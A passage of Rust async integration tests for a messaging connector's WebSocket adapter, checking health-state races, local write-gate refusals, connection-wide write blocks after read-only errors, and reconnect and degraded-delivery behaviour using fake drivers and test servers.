    fields.insert(
        ext_ws::TOKEN.to_string(),
        Zeroizing::new(DEFAULT_TEST_WS_TOKEN.to_string()),
    );
    let conn = h
        .conns
        .create(&caller(WS, ME), ext_ws::ADAPTER, &fields, json!({}))
        .await
        .expect("create ext_ws connection")
        .id;

    // Pause `ExtWsHook::once` inside `fetch_connector_manifest`, right before `report_while_live`
    // and `set_live`, while a concurrent task marks `reauth` before `stop` propagates.
    let entered = Arc::new(tokio::sync::Notify::new());
    let release = Arc::new(tokio::sync::Notify::new());
    driver.set_ops_manifest_barrier(entered.clone(), release.clone());

    h.flush_events().await;
    tokio::time::timeout(Duration::from_secs(5), entered.notified())
        .await
        .expect("ExtWsHook entered fetch_connector_manifest");

    h.conns
        .record(WS, &conn, Health::Auth("calendar auth revoked".into()))
        .await;
    let before_skipped = metric_count(
        counts,
        "steve_connections_stale_live_health_skipped_total",
        &[("status", "reauth")],
    );

    release.notify_one();

    let drivers = h.channels.drivers();
    eventually(
        "ExtWsHook skips stale Health::Ok on reauth without registering live session",
        || {
            let conn = conn.clone();
            async move {
                metric_count(
                    counts,
                    "steve_connections_stale_live_health_skipped_total",
                    &[("status", "reauth")],
                ) == before_skipped + 1
                    && drivers.get(&conn).is_none()
            }
        },
    )
    .await;

    // Give the hook task a brief tick to verify it returned cleanly instead of registering later.
    tokio::time::sleep(Duration::from_millis(50)).await;

    let (status, open_decision) = h
        .env
        .store()
        .read(|r| -> steve_channels::ChannelResult<(String, bool)> {
            let row = steve_store::Connections(r).get(&conn)?.expect("conn row");
            let dec = steve_store::DecisionRows(r)
                .open_for(WS, steve_modules::accounts::connections::SUBJECT, &conn)?
                .is_some();
            Ok((row.status, dec))
        })
        .unwrap();
    assert_eq!(status, "reauth");
    assert!(
        open_decision,
        "reauth decision must remain open after stale handshake Health::Ok"
    );
    assert!(drivers.get(&conn).is_none());
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn ext_ws_e2e_local_write_gate_reasons_owner_command_under_reply_off_and_external_block() {
    use steve_modules::accounts::connections::BlockScope;
    use steve_store::channel_spaces::preferences::{self as space_prefs, Preference};
    use steve_store::channel_spaces::registration;
    use steve_store::testkit::channels as tk_ch;

    let _metric_guard = metric_test_lock().await;
    let counts = ensure_metric_recorder();

    let h = OutboxTestEnv::with_stub(None);
    let fake = Arc::new(FakeChannelDriver::new(CapabilityProfile::DelegatedUser));
    let server = WsChannelServer::start(DEFAULT_TEST_WS_TOKEN, fake.clone())
        .await
        .expect("start ws server");

    let mut fields = BTreeMap::new();
    fields.insert(ext_ws::URL.to_string(), Zeroizing::new(server.ws_url()));
    fields.insert(
        ext_ws::TOKEN.to_string(),
        Zeroizing::new(DEFAULT_TEST_WS_TOKEN.to_string()),
    );
    let conn = h
        .conns
        .create(&caller(WS, ME), ext_ws::ADAPTER, &fields, json!({}))
        .await
        .expect("create ws connection")
        .id;
    h.flush_events().await;
    eventually("e2e ws driver registered and subscribed", || async {
        h.channels.drivers().get(&conn).is_some() && fake.subscriber_count() > 0
    })
    .await;

    h.env
        .gateway
        .script(CHECK_HEAD, r#"{"verdict":"pass","spans":[]}"#);
    h.env
        .gateway
        .script("你是一道隐私关卡", r#"{"verdict":"safe","why":"公开询问"}"#);
    h.env.gateway.script(
        H_SAFETY,
        r#"{"text":"已完成查询。","needs_approval":false,"why":"按指令"}"#,
    );
    seed::connections::set_channel_trigger(
        h.env.store(),
        &json!({"on":true,"words":["/a"],"where":["*"],"who":["*"],"reply":"thread","mark":true})
            .to_string(),
        &conn,
    )
    .expect("set /a trigger");

    // Seed sibling space on the same connection so we can distinguish target/local refusals
    // from connection-wide 24h `chan_write_blocks` writes.
    fake.upsert_space(
        SpaceMetadata {
            space_id: RemoteSpaceId::new("oc_sibling_e2e"),
            kind: V2SpaceKind::Group,
            name: "Sibling Group".into(),
            topic: None,
            avatar_url: None,
            avatar_asset_id: None,
            member_count: Some(2),
            human_member_count: Some(2),
            bot_member_count: Some(0),
            external_boundary: ExternalBoundary::InternalOnly,
            shared_space_key: None,
            archived: false,
            native_url: None,
        },
        Vec::new(),
        false,
    );
    fake.inject_message(
        RemoteSpaceId::from("oc_sibling_e2e"),
        PrincipalRef::human(DEFAULT_PEER_ID, "Ada"),
        ActorOrigin::Peer,
        MessageContent::plain("sibling baseline"),
        None,
        None,
    );
    let peer_loc = fake.inject_message(
        RemoteSpaceId::from(DEFAULT_GROUP_SPACE),
        PrincipalRef::human(DEFAULT_PEER_ID, "Ada"),
        ActorOrigin::Peer,
        MessageContent::plain("normal message"),
        None,
        None,
    );
    let peer_ext_id = peer_loc.platform_id.as_ref().unwrap().as_str().to_owned();

    let space_ids_slot = Arc::new(Mutex::new(None::<(String, String, String)>));
    eventually("group and sibling spaces persisted", || {
        let store = h.env.store();
        let peer_ext_id = peer_ext_id.clone();
        let conn_id = conn.clone();
        let slot = space_ids_slot.clone();
        async move {
            let out = store.read(|r| -> steve_channels::ChannelResult<_> {
                let g = spaces::find_as(r, WS, &conn_id, DEFAULT_GROUP_SPACE, None)?;
                let sib = spaces::find_as(r, WS, &conn_id, "oc_sibling_e2e", None)?;
                let pm = match g.as_ref() {
                    Some(space) => steve_store::channel_message_repo::ingress::by_external(
                        r,
                        &space.id,
                        &peer_ext_id,
                    )?,
                    None => None,
                };
                Ok((g.map(|s| s.id), sib.map(|s| s.id), pm))
            });
            match out {
                Ok((Some(g), Some(sib), Some(pm))) => {
                    *slot.lock().unwrap() = Some((g, sib, pm));
                    true
                }
                _ => false,
            }
        }
    })
    .await;
    let (group_space_id, sibling_space_id, peer_msg_id) =
        space_ids_slot.lock().unwrap().clone().unwrap();

    let store = h.env.store();
    let who = caller(WS, ME);
    let now = h.channels.now();

    let assert_no_conn_block = |label: &str| {
        let sib_block = store
            .read(|r| steve_channels::write_blocks::active(r, &conn, &sibling_space_id, now + 1000))
            .unwrap();
        assert_eq!(
            sib_block, None,
            "{label}: local refusal must NEVER write connection-wide chan_write_blocks"
        );
    };

    // 1. Under `participation_mode = off`:
    //    (a) Automated/non-trigger Outbox send fails with `space_off` (NOT `-32006`),
    //        increments `steve_channel_v2_write_gate_total`, and writes no `chan_write_blocks`.
    store
        .write(|w| {
            space_prefs::set_participation_mode(
                w,
                &group_space_id,
                steve_types::ParticipationMode::Off,
                true,
                1,
                now + 1,
            )
        })
        .unwrap();

    let before_off = metric_count(
        counts,
        "steve_channel_v2_write_gate_total",
        &[("path", "send_intent"), ("result", "space_off")],
    );
    let d_off = h
        .outbox
        .submit(
            &h.channels,
            &who,
            DeliveryIntent {
                key: "k_hwg_off_auto".into(),
                identity: PipelineIdentity::AsYou,
                content: PipelineContent {
                    markdown: "auto reply while off".into(),
                    ..Default::default()
                },
                source_message_id: Some(peer_msg_id.clone()),
                space_id: None,
                party_id: None,
                reason: "reply".into(),
                urgency: "normal".into(),
            },
        )
        .await
        .expect("submit outbox under off");
    let checking = || {
        inspect::messages::message_count_by_draft(store).unwrap()[0]
            .as_i64()
            .unwrap()
    };
    eventually("draft check finishes", || async {
        if checking() == 0 {
            return true;
        }
        h.outbox.send_due(&h.channels).await;
        checking() == 0
    })
    .await;
    steve_modules::decisions::dispatch(
        &h.env.modules,
        &who,
        d_off.decision_id.as_deref().unwrap(),
        "yes",
        "",
    )
    .expect("approve draft")
    .expect("decision");
    h.env.clock.advance(11_000);
    assert_eq!(h.outbox.send_due(&h.channels).await, 0);
    let err_off = tk_ch::outbound(store)
        .unwrap()
        .into_iter()
        .find(|r| r.id == d_off.message_id)
        .and_then(|r| r.decision)
        .expect("fail decision for space_off")
        .question;
    assert!(
        err_off.contains("[hub_write_gate space_off]"),
        "expected space_off tag in delivery_error, got: {err_off}"
    );
    assert!(!err_off.contains("只读：渠道服务不允许发送"));
    assert!(!err_off.contains("-32006"));
    assert_eq!(
        metric_count(
            counts,
            "steve_channel_v2_write_gate_total",
            &[("path", "send_intent"), ("result", "space_off")],
        ) - before_off,
        1
    );
    assert_no_conn_block("space_off");

    //    (b) Owner `/a` (`Auth::Trigger`) succeeds under `participation_mode = off`.
    fake.inject_message(
        RemoteSpaceId::from(DEFAULT_GROUP_SPACE),
        PrincipalRef::human(DEFAULT_OWNER_ID, "Owner"),
        ActorOrigin::SelfManual,
        MessageContent::plain("/a 帮我总结一下"),
        None,
        None,
    );
    eventually(
        "owner /a reply sent while participation_mode=off",
        || async { fake.sent_messages().len() == 1 },
    )
    .await;

    //    (c) Retrying a failed owner `/a` (`Auth::Decision` with `on_behalf = "proxy"`) ALSO
    //        succeeds while `participation_mode = off`.
    fake.fail_next_send_with(ChannelError::simple(
        ChannelErrorCode::UnsupportedContent,
        RetryDirective::Never,
        ErrorScope::Operation,
    ));
    let retry_cmd_loc = fake.inject_message(
        RemoteSpaceId::from(DEFAULT_GROUP_SPACE),
        PrincipalRef::human(DEFAULT_OWNER_ID, "Owner"),
        ActorOrigin::SelfManual,
        MessageContent::plain("/a 再试一次这个指令"),
        None,
        None,
    );
    let _ = retry_cmd_loc;
    let failed_slot = Arc::new(Mutex::new(None::<(String, String)>));
    eventually("failed owner /a enters failed + decision", || {
        let slot = failed_slot.clone();
        let off_id = d_off.message_id.clone();
        async move {
            let rows = tk_ch::outbound(store).unwrap();
            let found = rows
                .into_iter()
                .find(|r| r.id != off_id && r.status == "failed" && r.decision.is_some());
            if let Some(r) = found {
                *slot.lock().unwrap() = Some((r.id, r.decision.unwrap().id));
                true
            } else {
                false
            }
        }
    })
    .await;
    let (failed_cmd_id, failed_cmd_did) = failed_slot.lock().unwrap().clone().unwrap();
    steve_modules::decisions::dispatch(&h.env.modules, &who, &failed_cmd_did, "retry", "")
        .expect("retry decision")
        .expect("decision");
    assert_eq!(h.outbox.send_due(&h.channels).await, 1);
    assert_eq!(fake.sent_messages().len(), 2);
    let retried_status = tk_ch::outbound(store)
        .unwrap()
        .into_iter()
        .find(|r| r.id == failed_cmd_id)
        .expect("retried outbound row")
        .status;
    assert_eq!(retried_status, "sent");

    //    (d) Peer `/a` under `participation_mode = off` is NOT an owner command -> blocked locally with
    //        `space_off` and writes no `chan_write_blocks`.
    let before_peer_off = metric_count(
        counts,
        "steve_channel_v2_write_gate_total",
        &[("path", "send_intent"), ("result", "space_off")],
    );
    fake.inject_message(
        RemoteSpaceId::from(DEFAULT_GROUP_SPACE),
        PrincipalRef::human(DEFAULT_PEER_ID, "Ada"),
        ActorOrigin::Peer,
        MessageContent::plain("/a 请帮我回一下"),
        None,
        None,
    );
    eventually("peer /a refused by space_off", || async {
        metric_count(
            counts,
            "steve_channel_v2_write_gate_total",
            &[("path", "send_intent"), ("result", "space_off")],
        ) > before_peer_off
    })
    .await;
    assert_eq!(fake.sent_messages().len(), 2);
    assert_no_conn_block("peer /a space_off");

    // Restore `participation_mode = active` for the remaining local refusal checks.
    store
        .write(|w| {
            space_prefs::set_participation_mode(
                w,
                &group_space_id,
                steve_types::ParticipationMode::Active,
                true,
                2,
                now + 2,
            )
        })
        .unwrap();

    // 2. Local refusals via `ExtWs` `ActAsUser::send` & `Outbox`:
    //    `disclosure_blocked`, target-only `write_blocked`, and `space_attention_blocked`.
    let cx = h.conns.cx(WS, &conn).unwrap();
    let act_target = ActTarget::Space {
        ext_id: DEFAULT_GROUP_SPACE.into(),
    };
    let assert_local_rejected = |err: AdapterError, expected_tag: &str| {
        let msg = err.to_string();
        assert!(
            matches!(err, AdapterError::Provider(ProviderError::Rejected(_))),
            "local refusal {expected_tag} must map to Rejected (never Blocked), got: {err:?}"
        );
        assert!(
            msg.contains(expected_tag),
            "expected {expected_tag} in error message, got: {msg}"
        );
        assert!(
            !msg.contains("只读：渠道服务不允许发送"),
            "must not fake zh-CN channel read-only: {msg}"
        );
        assert!(!msg.contains("-32006"), "must not contain -32006: {msg}");
    };

    //    (a) disclosure_blocked (also exercised end-to-end via Outbox approve -> send_due!)
    let d_disc = h
        .outbox
        .submit(
            &h.channels,
            &who,
            DeliveryIntent {
                key: "k_hwg_disc".into(),
                identity: PipelineIdentity::AsYou,
                content: PipelineContent {
                    markdown: "Follow up on ConfidentialProjectAlpha today".into(),
                    ..Default::default()
                },
                source_message_id: Some(peer_msg_id.clone()),
                space_id: None,
                party_id: None,
                reason: "reply".into(),
                urgency: "normal".into(),
            },
        )
        .await
        .expect("submit outbox before secret space exists");
    eventually("disclosure draft check finishes", || async {
        if checking() == 0 {
            return true;
        }
        h.outbox.send_due(&h.channels).await;
        checking() == 0
    })
    .await;
    steve_modules::decisions::dispatch(
        &h.env.modules,
        &who,
        d_disc.decision_id.as_deref().unwrap(),
        "yes",
        "",
    )
    .expect("approve disc draft")
    .expect("decision");
    store
        .write(|w| {
            registration::create(
                w,
                &registration::Space {
                    ws: WS,
                    system: ext_ws::SYSTEM,
                    connection: &conn,
                    kind: "group",
                    external: "oc_secret_e2e",
                    name: "ConfidentialProjectAlpha",
                    member_count: 2,
                    bot_count: None,
                    membership_verified_conn: None,
                    has_external: false,
                    disclosure: "internal",
                    participation_mode: steve_types::ParticipationMode::Active,
                    platform: Some("feishu"),
                    now: now + 3,
                },
            )
        })
        .unwrap();
    h.env.clock.advance(11_000);
    let before_disc = metric_count(
        counts,
        "steve_channel_v2_write_gate_total",
        &[("path", "send_intent"), ("result", "disclosure_blocked")],
    );
    assert_eq!(h.outbox.send_due(&h.channels).await, 0);
    let disc_delivery_err = tk_ch::outbound(store)
        .unwrap()
        .into_iter()
        .find(|r| r.id == d_disc.message_id)
        .and_then(|r| r.decision)
        .expect("fail decision for disclosure_blocked")
        .question;
    assert!(disc_delivery_err.contains("[hub_write_gate disclosure_blocked]"));
    assert!(!disc_delivery_err.contains("只读：渠道服务不允许发送"));
    assert!(!disc_delivery_err.contains("-32006"));
    assert_eq!(
        metric_count(
            counts,
            "steve_channel_v2_write_gate_total",
            &[("path", "send_intent"), ("result", "disclosure_blocked")],
        ) - before_disc,
        1
    );
    assert_no_conn_block("disclosure_blocked");

    //    (b) target-only `write_blocked` does NOT expand to connection-wide block on sibling space
    store
        .write(|w| {
            steve_channels::write_blocks::record(
                w,
                WS,
                &conn,
                &group_space_id,
                BlockScope::Target,
                "target only cached reason",
                now + 4,
            )
        })
        .unwrap();
    let before_wb = metric_count(
        counts,
        "steve_channel_v2_write_gate_total",
        &[("path", "send_intent"), ("result", "write_blocked")],
    );
    let wb_err = ActAsUser::send(
        &*h.self_ext,
        &cx,
        &act_target,
        &OutContent::text("normal ping"),
        &SendKey("k_act_wb".into()),
    )
    .await
    .unwrap_err();
    assert_local_rejected(wb_err, "[hub_write_gate write_blocked]");
    assert_eq!(
        metric_count(
            counts,
            "steve_channel_v2_write_gate_total",
            &[("path", "send_intent"), ("result", "write_blocked")],
        ) - before_wb,
        1
    );
    assert_no_conn_block("target write_blocked");
    store
        .write(|w| steve_channels::write_blocks::lift_connection(w, &conn, true))
        .unwrap();

    //    (c) `space_attention_blocked` refuses with `[hub_write_gate space_attention_blocked]`
    //        and writes no `chan_write_blocks`.
    store
        .write(|w| {
            space_prefs::set(
                w,
                WS,
                &group_space_id,
                Preference::Attention("blocked"),
                now + 5,
            )
        })
        .unwrap();
    let before_attn = metric_count(
        counts,
        "steve_channel_v2_write_gate_total",
        &[
            ("path", "send_intent"),
            ("result", "space_attention_blocked"),
        ],
    );
    let attn_err = ActAsUser::send(
        &*h.self_ext,
        &cx,
        &act_target,
        &OutContent::text("normal ping"),
        &SendKey("k_act_attn".into()),
    )
    .await
    .unwrap_err();
    assert_local_rejected(attn_err, "[hub_write_gate space_attention_blocked]");
    assert_eq!(
        metric_count(
            counts,
            "steve_channel_v2_write_gate_total",
            &[
                ("path", "send_intent"),
                ("result", "space_attention_blocked")
            ],
        ) - before_attn,
        1
    );
    assert_no_conn_block("space_attention_blocked");
    store
        .write(|w| {
            space_prefs::set(
                w,
                WS,
                &group_space_id,
                Preference::Attention("realtime"),
                now + 6,
            )
        })
        .unwrap();

    // 3. Genuine external plugin `-32006` (`WriteForbidden`) from `FakeChannelDriver`:
    //    MUST still map to `ProviderError::Blocked(BlockScope::Connection, ... -32006)`,
    //    persist `connections.config["write_policy"] = "forbidden"`, and write connection-wide
    //    24h `chan_write_blocks` (visible on the sibling space).
    fake.fail_next_send_with(ChannelError::write_forbidden());
    let ext_err = ActAsUser::send(
        &*h.self_ext,
        &cx,
        &act_target,
        &OutContent::text("hello external read-only"),
        &SendKey("k_act_ext_readonly".into()),
    )
    .await
    .unwrap_err();
    match &ext_err {
        AdapterError::Provider(ProviderError::Blocked(BlockScope::Connection, msg)) => {
            assert!(
                msg.contains("write_forbidden (-32006)"),
                "expected external -32006 marker, got: {msg}"
            );
        }
        other => panic!("expected Connection Blocked for genuine -32006, got: {other:?}"),
    }
    let conn_row = store
        .read(|r| steve_store::Connections(r).get(&conn))
        .unwrap()
        .unwrap();
    assert_eq!(
        conn_row.config.get("write_policy").and_then(|v| v.as_str()),
        Some("forbidden")
    );

    // And when driven through Outbox (`fake.fail_next_send_with(ChannelError::write_forbidden())`
    // while `config["write_policy"]` was not yet latched), Outbox records connection-wide 24h
    // `chan_write_blocks` onto the sibling space as well!
    store
        .write(|w| {
            let mut row = steve_store::Connections(w).get(&conn)?.unwrap();
            row.config.as_object_mut().unwrap().remove("write_policy");
            steve_store::Connections(w).update(&row, now + 7)
        })
        .unwrap();
    let d_ext = h
        .outbox
        .submit(
            &h.channels,
            &who,
            DeliveryIntent {
                key: "k_hwg_ext_ro".into(),
                identity: PipelineIdentity::AsYou,
                content: PipelineContent {
                    markdown: "trigger genuine -32006 in outbox".into(),
                    ..Default::default()
                },
                source_message_id: Some(peer_msg_id),
                space_id: None,
                party_id: None,
                reason: "reply".into(),
                urgency: "normal".into(),
            },
        )
        .await
        .expect("submit ext ro outbox");
    eventually("ext ro draft check finishes", || async {
        if checking() == 0 {
            return true;
        }
        h.outbox.send_due(&h.channels).await;
        checking() == 0
    })
    .await;
    steve_modules::decisions::dispatch(
        &h.env.modules,
        &who,
        d_ext.decision_id.as_deref().unwrap(),
        "yes",
        "",
    )
    .expect("approve ext ro draft")
    .expect("decision");
    h.env.clock.advance(11_000);
    fake.fail_next_send_with(ChannelError::write_forbidden());
    assert_eq!(h.outbox.send_due(&h.channels).await, 0);

    let ext_delivery_err = tk_ch::outbound(store)
        .unwrap()
        .into_iter()
        .find(|r| r.id == d_ext.message_id)
        .and_then(|r| r.decision)
        .expect("fail decision for external -32006")
        .question;
    assert!(ext_delivery_err.contains("[ext_ws write_forbidden (-32006)]"));
    let sib_block = store
        .read(|r| steve_channels::write_blocks::active(r, &conn, &sibling_space_id, now + 1000))
        .unwrap();
    assert!(
        sib_block
            .as_deref()
            .is_some_and(|s| s.contains("write_forbidden (-32006)")),
        "genuine external -32006 must write connection-wide 24h chan_write_blocks visible on sibling space, got: {sib_block:?}"
    );
}

#[cfg(unix)]
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn ext_ws_reconnect_with_degraded_restricted_preserves_forbidden_policy_and_blocks_until_ready()
 {
    use steve_modules::accounts::connections::BlockScope;

    let h = Harness::new();
    let tmp = tempfile::tempdir().unwrap();
    let sock = tmp.path().join("reconnect-add1.sock");

    // 1. Connect initially healthy, then transition to genuine read-only (`Ready` + `Forbidden`)
    //    and record a 24h `EVERY_CHAT` (`BlockScope::Connection`) write block.
    let fake1 = Arc::new(FakeChannelDriver::new(CapabilityProfile::DelegatedUser));
    let srv1 = UnixChannelServer::bind(&sock, fake1.clone()).expect("bind srv1");
    let conn = h.connect_unix(ext_ws::ADAPTER, &sock, json!({})).await;
    eventually("srv1 connected and subscribed", || async {
        h.channels.drivers().get(&conn).is_some() && fake1.subscriber_count() > 0
    })
    .await;

    fake1.set_auth_and_write_policy(
        AuthState::Ready,
        WritePolicy::Forbidden,
        Some("read_only".into()),
    );
    eventually(
        "write_policy=forbidden persisted on initial session",
        || async {
            h.env
                .store()
                .read(|r| steve_store::Connections(r).get(&conn))
                .ok()
                .flatten()
                .and_then(|row| row.config.get("write_policy").cloned())
                == Some(json!("forbidden"))
        },
    )
    .await;

    let now = h.channels.now();
    h.env
        .store()
        .write(|w| {
            steve_channels::write_blocks::record(
                w,
                WS,
                &conn,
                "spc_any_chat",
                BlockScope::Connection,
                "external -32006 write_forbidden",
                now,
            )
        })
        .unwrap();

    // 2. Simulate disconnect + offline reconnect with cached identity (`Degraded` + `Restricted`):
    //    pause cleanly so srv1 closes, swap listener to srv2 preconfigured with (Degraded, Restricted),
    //    then resume -> ExtWsHook::once runs on the degraded cached handshake.
    let who = caller(WS, ME);
    h.conns.patch(&who, &conn, Some(true), None).unwrap();
    h.flush_events().await;
    eventually("feed stopped cleanly on pause", || async {
        h.channels.drivers().get(&conn).is_none()
    })
    .await;
    drop(srv1);

    let fake2 = Arc::new(FakeChannelDriver::new(CapabilityProfile::DelegatedUser));
    fake2.set_auth_and_write_policy(
        AuthState::Degraded,
        WritePolicy::Restricted,
        Some("gateway_disconnected".into()),
    );
    let srv2 = UnixChannelServer::bind(&sock, fake2.clone()).expect("bind srv2");
    h.conns.patch(&who, &conn, Some(false), None).unwrap();
    h.flush_events().await;

    eventually(
        "srv2 reconnected with Degraded + Restricted hello",
        || async {
            h.channels
                .drivers()
                .get(&conn)
                .is_some_and(|b| b.effective_hello().auth_state == AuthState::Degraded)
                && fake2.subscriber_count() > 0
        },
    )
    .await;

    // Live health check (`provider.rs:1333`) and fresh ephemeral health check (`provider.rs:1361`)
    // under Degraded + Restricted must also leave persisted write_policy & chan_write_blocks intact.
    let cx = h.conns.cx(WS, &conn).unwrap();
    let _ = h.self_ext.health(&cx).await;
    let cold_ext = ExtWs::with_timing(fast_timing());
    let _ = cold_ext.health(&cx).await;

    let (policy_after_degraded, block_after_degraded) = h
        .env
        .store()
        .read(|r| -> steve_channels::ChannelResult<_> {
            let row = steve_store::Connections(r).get(&conn)?.expect("conn row");
            let policy = row
                .config
                .get("write_policy")
                .and_then(|v| v.as_str())
                .map(str::to_owned);
            let active = steve_channels::write_blocks::active(r, &conn, "spc_sibling", now + 10)?;
            Ok((policy, active))
        })
        .unwrap();
    assert_eq!(
        policy_after_degraded.as_deref(),
        Some("forbidden"),
        "offline Degraded + Restricted reconnect/health must NOT overwrite forbidden write_policy"
    );
    assert!(
        block_after_degraded.is_some(),
        "offline Degraded + Restricted reconnect must NOT lift EVERY_CHAT 24h block"
    );

    // 3. Recovery via live `AuthStateChanged(Ready, Allowed)` updates write_policy="allowed"
    //    and lifts the connection-wide block (`inbound_v2.rs`).
    fake2.set_auth_and_write_policy(AuthState::Ready, WritePolicy::Allowed, None);
    eventually(
        "live Ready + Allowed updates write_policy=allowed and lifts EVERY_CHAT block",
        || async {
            h.env
                .store()
                .read(|r| -> steve_channels::ChannelResult<bool> {
                    let row = steve_store::Connections(r).get(&conn)?.expect("conn row");
                    let pol_ok =
                        row.config.get("write_policy").and_then(|v| v.as_str()) == Some("allowed");
                    let block_none =
                        steve_channels::write_blocks::active(r, &conn, "spc_sibling", now + 10)?
                            .is_none();
                    Ok(pol_ok && block_none)
                })
                .unwrap_or(false)
        },
    )
    .await;

    // 4. Also verify fresh handshake `ExtWsHook::once` (`feed.rs`) with `(Ready, Allowed)` lifts
    //    an active `EVERY_CHAT` block and updates persisted `write_policy`.
    h.conns.patch(&who, &conn, Some(true), None).unwrap();
    h.flush_events().await;
    eventually("feed stopped cleanly before srv3", || async {
        h.channels.drivers().get(&conn).is_none()
    })
    .await;
    drop(srv2);

    h.env
        .store()
        .write(|w| {
            let mut row = steve_store::Connections(w).get(&conn)?.expect("conn row");
            row.config["write_policy"] = json!("forbidden");
            steve_store::Connections(w).update(&row, now + 20)?;
            steve_channels::write_blocks::record(
                w,
                WS,
                &conn,
                "spc_any_chat",
                BlockScope::Connection,
                "external -32006 write_forbidden",
                now + 20,
            )?;
            Ok::<_, steve_store::StoreError>(())
        })
        .unwrap();

    let fake3 = Arc::new(FakeChannelDriver::new(CapabilityProfile::DelegatedUser));
    fake3.set_auth_and_write_policy(AuthState::Ready, WritePolicy::Allowed, None);
    let _srv3 = UnixChannelServer::bind(&sock, fake3.clone()).expect("bind srv3");
    h.conns.patch(&who, &conn, Some(false), None).unwrap();
    h.flush_events().await;
    eventually(
        "handshake Ready + Allowed lifts EVERY_CHAT block and updates write_policy=allowed",
        || async {
            h.env
                .store()
                .read(|r| -> steve_channels::ChannelResult<bool> {
                    let row = steve_store::Connections(r).get(&conn)?.expect("conn row");
                    let pol_ok =
                        row.config.get("write_policy").and_then(|v| v.as_str()) == Some("allowed");
                    let block_none =
                        steve_channels::write_blocks::active(r, &conn, "spc_sibling", now + 25)?
                            .is_none();
                    Ok(pol_ok && block_none)
                })
                .unwrap_or(false)
        },
    )
    .await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn ext_ws_e2e_degraded_defers_without_unknown_backoff_and_recovers_or_expires() {
    use steve_channels::outbound::{FAIL_OPTIONS, LATE_MS, QueueDue};
    use steve_modules::accounts::connections::BlockScope;
    use steve_runtime::due::DueSource;
    use steve_store::channel_spaces::preferences as space_prefs;
    use steve_store::testkit::channels as tk_ch;

    let h = OutboxTestEnv::with_stub(None);
    let fake = Arc::new(FakeChannelDriver::new(CapabilityProfile::DelegatedUser));
    let server = WsChannelServer::start(DEFAULT_TEST_WS_TOKEN, fake.clone())
        .await
        .expect("start ws server");

    let mut fields = BTreeMap::new();
    fields.insert(ext_ws::URL.to_string(), Zeroizing::new(server.ws_url()));
    fields.insert(
        ext_ws::TOKEN.to_string(),
        Zeroizing::new(DEFAULT_TEST_WS_TOKEN.to_string()),
    );
    let conn = h
        .conns
        .create(&caller(WS, ME), ext_ws::ADAPTER, &fields, json!({}))
        .await
        .expect("create ws connection")
        .id;
    h.flush_events().await;
    eventually("degraded e2e driver ready", || async {
        h.channels.drivers().get(&conn).is_some() && fake.subscriber_count() > 0
    })
    .await;

    h.env
        .gateway
        .script(CHECK_HEAD, r#"{"verdict":"pass","spans":[]}"#);

    fake.upsert_space(
        SpaceMetadata {
            space_id: RemoteSpaceId::new("oc_sibling_deg"),
            kind: V2SpaceKind::Group,
            name: "Sibling Group".into(),
            topic: None,
            avatar_url: None,
            avatar_asset_id: None,
            member_count: Some(2),
            human_member_count: Some(2),
            bot_member_count: Some(0),
            external_boundary: ExternalBoundary::InternalOnly,
            shared_space_key: None,
            archived: false,
            native_url: None,
        },
        Vec::new(),
        false,
    );
    fake.inject_message(
        RemoteSpaceId::from("oc_sibling_deg"),
        PrincipalRef::human(DEFAULT_PEER_ID, "Ada"),
        ActorOrigin::Peer,
        MessageContent::plain("sibling ping"),
        None,
        None,
    );
    let peer_loc = fake.inject_message(
        RemoteSpaceId::from(DEFAULT_GROUP_SPACE),
        PrincipalRef::human(DEFAULT_PEER_ID, "Ada"),
        ActorOrigin::Peer,
        MessageContent::plain("main ping"),
        None,
        None,
    );
    let peer_ext = peer_loc.platform_id.as_ref().unwrap().as_str().to_owned();

    let ids_slot = Arc::new(Mutex::new(None::<(String, String, String)>));
    eventually("spaces and peer message persisted", || {
        let store = h.env.store();
        let peer_ext = peer_ext.clone();
        let conn_id = conn.clone();
        let slot = ids_slot.clone();
        async move {
            let res = store.read(|r| -> steve_channels::ChannelResult<_> {
                let g = spaces::find_as(r, WS, &conn_id, DEFAULT_GROUP_SPACE, None)?;
                let sib = spaces::find_as(r, WS, &conn_id, "oc_sibling_deg", None)?;
                let pm = match g.as_ref() {
                    Some(s) => steve_store::channel_message_repo::ingress::by_external(
                        r, &s.id, &peer_ext,
                    )?,
                    None => None,
                };
                Ok((g.map(|s| s.id), sib.map(|s| s.id), pm))
            });
            if let Ok((Some(g), Some(sib), Some(pm))) = res {
                *slot.lock().unwrap() = Some((g, sib, pm));
                true
            } else {
                false
            }
        }
    })
    .await;
    let (group_space_id, sibling_space_id, peer_msg_id) = ids_slot.lock().unwrap().clone().unwrap();

    let store = h.env.store();
    let who = caller(WS, ME);
    let due = QueueDue {
        channels: h.channels.downgrade(),
        outbox: h.outbox.clone(),
    };
    let approve_and_make_due = |key: &str, text: &str| {
        let store = store.clone();
        let outbox = h.outbox.clone();
        let channels = h.channels.clone();
        let modules = h.env.modules.clone();
        let who = who.clone();
        let peer_msg_id = peer_msg_id.clone();
        let key = key.to_string();
        let text = text.to_string();
        async move {
            let d = outbox
                .submit(
                    &channels,
                    &who,
                    DeliveryIntent {
                        key,
                        identity: PipelineIdentity::AsYou,
                        content: PipelineContent {
                            markdown: text,
                            ..Default::default()
                        },
                        source_message_id: Some(peer_msg_id),
                        space_id: None,
                        party_id: None,
                        reason: "reply".into(),
                        urgency: "normal".into(),
                    },
                )
                .await
                .expect("submit outbox");
            eventually("draft check settles", || async {
                let pending = tk_ch::inspect::messages::message_count_by_draft(&store).unwrap()[0]
                    .as_i64()
                    .unwrap();
                if pending == 0 {
                    return true;
                }
                outbox.send_due(&channels).await;
                false
            })
            .await;
            steve_modules::decisions::dispatch(
                &modules,
                &who,
                d.decision_id.as_deref().unwrap(),
                "yes",
                "",
            )
            .expect("approve draft")
            .expect("decision");
            d.message_id
        }
    };

    // 1. Sustained Degraded: keeps status = "pending", first_at = NULL, exponentially backs off
    //    (2s -> 4s -> 8s instead of hammering every 2s), and after LATE_MS fails with FAIL_OPTIONS.
    let m1 = approve_and_make_due("k_deg_sustain", "msg during degraded outage").await;
    fake.set_auth_and_write_policy(
        AuthState::Degraded,
        WritePolicy::Allowed,
        Some("reconnecting".into()),
    );
    eventually("driver sees Degraded", || async {
        h.channels
            .drivers()
            .get(&conn)
            .is_some_and(|b| b.effective_hello().auth_state == AuthState::Degraded)
    })
    .await;

    let t_send_at = h.env.clock.advance(11_000);
    due.run_due(t_send_at).await.expect("run_due #1");

